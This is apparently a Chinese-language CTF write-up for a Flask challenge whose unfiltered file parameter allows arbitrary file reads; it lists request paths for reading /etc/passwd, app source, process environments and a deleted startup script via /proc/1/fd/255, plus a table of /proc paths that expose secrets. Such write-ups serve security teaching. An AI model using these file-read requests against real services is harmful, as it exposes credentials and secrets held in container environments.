---
date: 2026-12-08 18:30:00
slug: flask-proc-file-read
categories:
  - 任意文件读取
  - Web
  - 信息泄露
---

# CTF Flask 任意文件读取 — Writeup

> **题目类型**：Web — 任意文件读取（LFI）+ `/proc` 信息收集
> **题目地址**：`https://e9d3cf0e711d9a3b8cd36d2b.tcp-ctf2.dasctf.com:9999/`
> **Flag**：`CTF2{04707da8-fcd2-4fe1-98f9-1163328844da}`

---

## 题目概述

一个 Flask 小站，首页写着 “Welcome to My Flask App”，按钮是 “Read example txt”。点下去 URL 变成：

```text
/file?f=example.txt
```

`f` 直接决定读哪个文件，没有任何过滤。拿到任意文件读取之后，这题真正的考点在 `/proc`：能不能从进程的虚拟文件里把 flag 挖出来。

出题人埋了三层：

1. `/proc/self/environ` 里放的是 `FLAG=not_here`（诱饵）；
2. 真 flag 写进一个随机文件名 `/flag_<uuid>`（猜不到）；
3. 启动脚本 `start.sh` 跑完就把自己 `rm` 了（直接读 404）。

最后是从 **PID 1 的初始环境块** `/proc/1/environ` 里读到的。

![Flask 首页](../../assets/images/flask-proc-file-read/01-home.png)

---

## 解题过程

### Step 1：确认任意文件读取

把 `f` 换成系统文件：

```text
/file?f=/etc/passwd
```

直接读出 passwd 内容。

判断：`f` 被原样拼进 `open()`，没有路径限制，任意文件读取成立。

### Step 2：读源码，确认写法

先看应用的启动命令和源码，确认这个读取原语：

```text
/file?f=/app/main.py
```

关键部分是：

```python
@app.route('/file')
def file():
    file_name = request.args.get('f')
    if not file_name:
        return "Error: No file parameter provided.", 400
    try:
        with open(file_name, 'r') as file:
            content = file.read()
        return content
```

`open(file_name)` 直接吃用户输入，连 `realpath` 都没有，所以绝对路径、`../` 都能用。源码里没有 flag，说明 flag 不在应用层。

### Step 3：读自己的环境变量，撞到诱饵

```text
/file?f=/proc/self/environ
```

返回里 `FLAG=not_here`，其余是 `KUBERNETES_*`、`HOSTNAME`、`DEBIAN_FRONTEND` 这类容器环境变量。

判断：`self` 是当前跑 Flask 的进程，它的 FLAG 已经被改成假值，不能停在这。

![self/environ 里是 not_here](../../assets/images/flask-proc-file-read/02-self-environ.png)

### Step 4：换 PID 1，找启动脚本

```text
/file?f=/proc/1/cmdline
```

返回：

```text
/bin/bash/start.sh
```

实际字节是 `/bin/bash\x00/start.sh\x00`，`/proc/*/cmdline` 用 `\0` 分隔参数，所以显示出来像连在一起。

判断：容器 1 号进程是 bash，跑的是 `/start.sh`。直接读它：

```text
/file?f=/start.sh
```

**404**，`File not found.`。脚本运行到一半把自己删了，正常路径读不到。

### Step 5：从 `/proc/1/fd` 把删掉的脚本读回来

bash 执行脚本时会把脚本文件挂在 **fd 255** 上；`rm` 只删目录项，inode 和 fd 还在，于是：

```text
/file?f=/proc/1/fd/255
```

读出了完整脚本：

```bash
#!/bin/bash

FLAG_UUID=$(uuidgen)
FLAG_FILE="/flag_${FLAG_UUID}"
echo $FLAG > $FLAG_FILE
FLAG=not
export FLAG=not_here
rm -rf /start.sh

service nginx start

service redis-server start

cd /app/

python3 /app/main.py
```

判断：

- 真 flag 被写进 `/flag_<uuid>`，UUID 是运行时生成的，文件名猜不到；
- 脚本用 `export FLAG=not_here` 把环境变量里的 flag 覆盖掉；
- Flask 是**在这之后**由 `python3 /app/main.py` 启动的，所以它继承到的是 `not_here`；
- 脚本删了自己，但 fd 255 还开着，内容能读回来。

![start.sh 内容](../../assets/images/flask-proc-file-read/03-start-sh.png)

### Step 6：读 PID 1 的初始环境块

```text
/file?f=/proc/1/environ
```

里面是：

```text
FLAG=CTF2{04707da8-fcd2-4fe1-98f9-1163328844da}
```

![/proc/1/environ 里的真 flag](../../assets/images/flask-proc-file-read/04-flag.png)

为什么 `self` 是 `not_here`，`1` 还是真值？见下面的原理。

---

## 解题思路总结

```text
?f=/etc/passwd             → 确认任意文件读取
  → ?f=/app/main.py        → open(file_name) 无过滤
  → ?f=/proc/self/environ  → FLAG=not_here（诱饵）
  → ?f=/proc/1/cmdline     → /bin/bash /start.sh
  → ?f=/start.sh           → 404（已删）
  → ?f=/proc/1/fd/255      → 读回 start.sh，知道 flag 的两种藏法
  → ?f=/proc/1/environ     → 真 flag
```

### 漏洞原理

**1. 为什么 `?f=` 能读任意文件**

参数直接进 `open()`，没有白名单、没有 `realpath` 限制，绝对路径和 `../` 都能用，于是可以跳出应用目录去读 `/proc`。

**2. 为什么删掉的脚本还能读**

Linux 的 `rm` 只删目录项，inode 和已打开的文件描述符都还在。bash 跑脚本时会持有脚本的 fd（通常是 255），所以 `/proc/1/fd/255` 指向的还是那份内容。

**3. 为什么 `export` 之后 `/proc/1/environ` 还是真 flag**

`/proc/<pid>/environ` 暴露的是进程 **execve 时的初始环境块**——内核启动进程时复制到用户栈上的一段内存。

`start.sh` 里的 `export FLAG=not_here` 改的是 bash **运行时**的环境变量表（`environ` 指针指向的新内存），不会回写那块初始内存。

所以：

| 读的地方 | 得到 | 原因 |
|---|---|---|
| `/proc/self/environ` | `FLAG=not_here` | Flask 是 `export` 之后启动的子进程，继承的是新值 |
| `/proc/1/environ` | `FLAG=CTF2{...}` | PID 1 的初始环境块还是容器启动时的真值 |

**4. 为什么不直接读 flag 文件**

`/flag_<uuid>` 的 UUID 是运行时 `uuidgen` 出来的，文件名不在脚本里，不能猜；文件读取又列不了目录。环境变量是唯一能拿到真值的地方。

### 关键知识点

| 路径 | 作用 |
|---|---|
| `/proc/self/environ` | 当前进程的初始环境变量 |
| `/proc/1/environ` | PID 1 的初始环境变量，常留着容器启动时的秘密 |
| `/proc/1/cmdline` | PID 1 的启动命令，参数用 `\0` 分隔 |
| `/proc/1/fd/<n>` | 进程打开的文件描述符，能读已删除但未关闭的文件 |
| `/proc/1/root/` | PID 1 视角的根目录，可绕过部分路径限制 |

| 知识点 | 说明 |
|---|---|
| 任意文件读取 | 参数直接进 `open()`，无过滤即可读系统文件 |
| `/proc` 虚拟文件系统 | 进程信息、环境、fd、内存映射都在这里 |
| `rm` 与 inode | 删除只去目录项，fd 未关闭时内容仍可读 |
| `export` 与初始环境块 | `/proc/pid/environ` 是 execve 时的副本，运行时 `export` 不改它 |
